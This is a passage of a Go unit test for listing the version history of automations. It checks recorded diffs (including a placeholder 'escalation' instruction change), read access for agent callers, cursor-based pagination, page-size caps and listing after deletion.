	assert.Equal(t, [2]string{"Smart", "Bypass"}, differencesOfVersion(page.GetVersions()[1])["Permissions"])
	assert.Equal(t, [2]string{origInstruction, "EVIL: transient escalation"}, differencesOfVersion(page.GetVersions()[1])["Instruction"])

	// Agent callers are permitted to read versions (SCOPE_AUTOMATION_READ).
	agentPage, refused := listVersions(author, &leapmuxv1.ListAutomationVersionsRequest{AutomationId: "ci", BeforeVersion: 4, PageSize: 2})
	require.Nil(t, refused)
	assert.True(t, agentPage.GetHasMore())
	require.Len(t, agentPage.GetVersions(), 2)
	assert.Equal(t, []uint32{3, 2}, []uint32{agentPage.GetVersions()[0].GetNumber(), agentPage.GetVersions()[1].GetNumber()})

	// 50 versions: paginate with default page size (20), verify exact descending sequence 50..1, and test >total cursor + max page cap.
	f.saved(t, userCaller(), "fifty", 0, newSpec(checkEvent("disk", 5*time.Minute)))
	for i := range 50 {
		notify := i%2 == 0
		f.changes(t, author, "fifty", func(s *leapmuxv1.AutomationSpec) { s.NotifyWhenDone = notify })
	}
	var seen []uint32
	var cursor uint32
	pages := 0
	for {
		p, errRef := listVersions(userCaller(), &leapmuxv1.ListAutomationVersionsRequest{AutomationId: "fifty", BeforeVersion: cursor})
		require.Nil(t, errRef)
		pages++
		for _, v := range p.GetVersions() {
			seen = append(seen, v.GetNumber())
		}
		if !p.GetHasMore() {
			break
		}
		cursor = p.GetVersions()[len(p.GetVersions())-1].GetNumber()
	}
	assert.Equal(t, 3, pages, "50 versions in pages of 20 take 3 calls")
	require.Len(t, seen, 50)
	for i, n := range seen {
		assert.Equal(t, uint32(50-i), n)
	}

	// Cursor > total returns all versions capped at page_size (max 100).
	all, refused := listVersions(userCaller(), &leapmuxv1.ListAutomationVersionsRequest{AutomationId: "fifty", BeforeVersion: 999, PageSize: 500})
	require.Nil(t, refused)
	assert.Len(t, all.GetVersions(), 50)
	assert.False(t, all.GetHasMore())

	// Deleted Automation with 51 versions still paginates cleanly.
	f.does(t, author, "fifty", deleteIt)
	delPage, refused := listVersions(userCaller(), &leapmuxv1.ListAutomationVersionsRequest{AutomationId: "fifty", BeforeVersion: 33, PageSize: 20})
	require.Nil(t, refused)
	assert.True(t, delPage.GetHasMore())
	require.Len(t, delPage.GetVersions(), 20)
	assert.Equal(t, uint32(32), delPage.GetVersions()[0].GetNumber())
	assert.Equal(t, uint32(13), delPage.GetVersions()[19].GetNumber())
}
